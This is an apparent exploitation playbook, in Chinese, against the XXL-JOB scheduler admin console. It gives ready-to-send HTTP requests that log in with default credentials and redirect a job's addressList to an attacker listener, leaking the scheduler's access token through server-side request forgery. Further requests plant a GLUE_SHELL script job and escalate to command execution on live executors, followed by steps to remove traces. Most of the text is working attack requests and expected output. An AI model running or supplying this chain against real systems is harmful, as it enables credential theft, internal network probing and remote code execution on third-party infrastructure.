# XXL-JOB 调度中心 /jobinfo/trigger addressList 任意指定 → 服务端 POST /run SSRF + accessToken 外泄（含 GLUE_SHELL 代码投递链）

## 0. 前置条件
- 调度中心 `xxl-job-admin` 可达（默认 8080 / context path `/xxl-job-admin`）。
- **已取得可触发任务的会话**：管理员 Cookie `XXL_JOB_LOGIN_IDENTITY`（默认口令 admin/123456 常见，见条目 `xxl-job-admin-3x-default-cred-admin-123456-takeover`），或任一拥有任务触发权限的账号。
- 存在至少一个任务（`/jobinfo/pageList` 可枚举 id）；或者有新增任务的权限（可自建组+任务，不必动线上任务）。
- 验证者侧有一个**调度中心可达**的 HTTP 监听地址（公网 OOB，或同网段 Pod IP）。
- 本机有系统代理必须 `--noproxy '*'` / `requests trust_env=False`，否则拿到代理页造成假 200。

## 1. 起监听（抓原始请求）
```bash
# 要看清请求头和 body，别只用 http.server（会跟随后续行为，丢失原始字节）
nc -lvvp 19100
# 或自写 python socket / perl IO::Socket::INET，把首包按字节写日志
```

## 2. 路径 A（最快）：劫持现成任务的 addressList
```http
POST /xxl-job-admin/jobinfo/trigger HTTP/1.0
Host: <SCHEDULER>:8080
Cookie: XXL_JOB_LOGIN_IDENTITY=<hex>
Content-Type: application/x-www-form-urlencoded
Content-Length: <按 body 计>

id=1&executorParam=zz&addressList=http://<OOB_IP>:19099/
```
回显：
```json
{"code":200,"msg":null,"content":null}
```
`addressList` 为空时调度中心走注册中心里的执行器列表；一旦显式给值，**服务端不做任何白名单/协议/内网地址校验**，直接按它发请求。

## 3. 路径 B（更干净，且证明代码投递）：自建执行器组 + GLUE_SHELL 任务
全部用同一个管理员 Cookie，串行四步：

```http
# 3.1 登录取会话
POST /xxl-job-admin/login HTTP/1.0
Content-Type: application/x-www-form-urlencoded

userName=admin&password=123456&ifRemember=on
→ Set-Cookie: XXL_JOB_LOGIN_IDENTITY=<hex>；{"code":200}

# 3.2 新建执行器组（addressType=1 手动录入）
POST /xxl-job-admin/jobgroup/save HTTP/1.0
Cookie: XXL_JOB_LOGIN_IDENTITY=<hex>
Content-Type: application/x-www-form-urlencoded

appname=artxprobe10&title=artx&addressType=1&addressList=http%3A%2F%2F<OOB_IP>%3A19100%2F
→ {"code":200}；随后 /jobgroup/pageList 取回新组 id（<gid>），默认组为 2 条

# 3.3 建 GLUE_SHELL 任务，脚本写在 glueSource（字段名 glueSource，注意不同工具会把它误显示）
POST /xxl-job-admin/jobinfo/add HTTP/1.0
Cookie: XXL_JOB_LOGIN_IDENTITY=<hex>
Content-Type: application/x-www-form-urlencoded

jobGroup=<gid>&jobDesc=artx&author=artx&scheduleType=NONE&executorHandler=artx
&glueType=GLUE_SHELL&glueSource=id%3Bhostname%3Buname%20-a&triggerStatus=0
→ {"code":200}；/jobinfo/pageList 取 <jid>

# 3.4 触发，并把 addressList 指到验证者
POST /xxl-job-admin/jobinfo/trigger HTTP/1.0
Cookie: XXL_JOB_LOGIN_IDENTITY=<hex>
Content-Type: application/x-www-form-urlencoded

id=<jid>&executorParam=&addressList=http%3A%2F%2F<OOB_IP>%3A19100%2F
→ {"code":200}
```

## 4. 监听端收到的东西（判据）
```
POST /run HTTP/1.1
XXL-JOB-ACCESS-TOKEN: default_token
User-Agent: Java/21
Host: <OOB_IP>:19100
Content-Length: 297

{"jobId":8,...,"glueType":"GLUE_SHELL","glueSource":"id; hostname; uname -a",...}
```
（路径 A 用 BEAN 任务时 body 为 282 字节、glueType=BEAN、glueSource 为空。）

四件事同时被证明：
1. **服务端请求伪造（POST SSRF）**：调度中心以自己身份主动访问验证者指定地址。
2. **凭据外泄**：请求头带调度中心自己的 `XXL-JOB-ACCESS-TOKEN`（本条实例为 `default_token`）——即使对方改过 accessToken，这一发也会交给你。
3. **代码投递面**：`GLUE_SHELL` 模式下 `glueSource` 就是待执行脚本，已原样送到任意接收端。
4. **调度劫持**：我方监听端回 `HTTP/1.0 200 {"code":200,...}`，调度中心即把该次记为成功 —— 可用于「让线上任务看似成功但实际未执行」的取证。

## 5. 升面到命令执行（有活执行器时）
1. `POST /xxl-job-admin/jobgroup/pageList` 读 `registryList` 拿存活执行器地址；
2. 把任务设为 GLUE_SHELL 并写 `glueSource`（`/jobinfo/add` 或 `/jobinfo/update`、`/jobcode/save`）；
3. 正常触发，或继续用 `addressList` 直接指定该执行器 → 执行器拉取并执行脚本。
执行器需支持 GLUE 且配置了 LogHandler，否则忽略 glueType（见条目 `xxl-job-executor-go-default-token-unauth-run-real-tasks` 的边界）。
拿到的 accessToken 也可直接用于执行器侧伪造注册/回调（见条目 `xxl-job-3x-default-accesstoken-registry-callback-forge`）。

## 6. 内网探测用法
`addressList` 可指向任意内网 `http://ip:port/`：收到的是 POST + JSON，对只接受特定 POST 路径的服务不一定触发业务，但**能确认目标机到该 ip:port 的出网可达性**；该请求本身会落到目标服务日志里，可用于验证日志注入/规则命中。

## 7. 收尾
```
POST /xxl-job-admin/jobinfo/remove   id=<jid>
POST /xxl-job-admin/jobgroup/remove  id=<gid>
```
再 `jobgroup/pageList` 确认组列表恢复原始数量，避免留痕与误触发。

## 8. 失败常见原因
| 现象 | 原因 |
|---|---|
| `{"code":500,...}` 或无返回 | Cookie 失效/非管理员/对该 job 无权限；先 `jobinfo/pageList` 确认能看到该 id |
| 触发 200 但监听端无包 | addressList 主机名解析失败、目标到监听端出网被安全组拦；换同网段地址二次确认 |
| 监听端只收到 GET / 空白 | 用了 `python -m http.server` 并被重定向；改原始 socket 抓包 |
| 收到包但 token 不是 default_token | 目标改过 accessToken——这就是本条的价值：凭据已被外泄，可直接复用 |
| `jobinfo/add` 返回非 200 | `jobGroup` 用了不存在的 gid；先 save 组再从 pageList 取 id |
| 想直接 RCE 却失败 | 无存活执行器（registryList 为空），只能止步于 SSRF + 代码投递 + token 泄露 |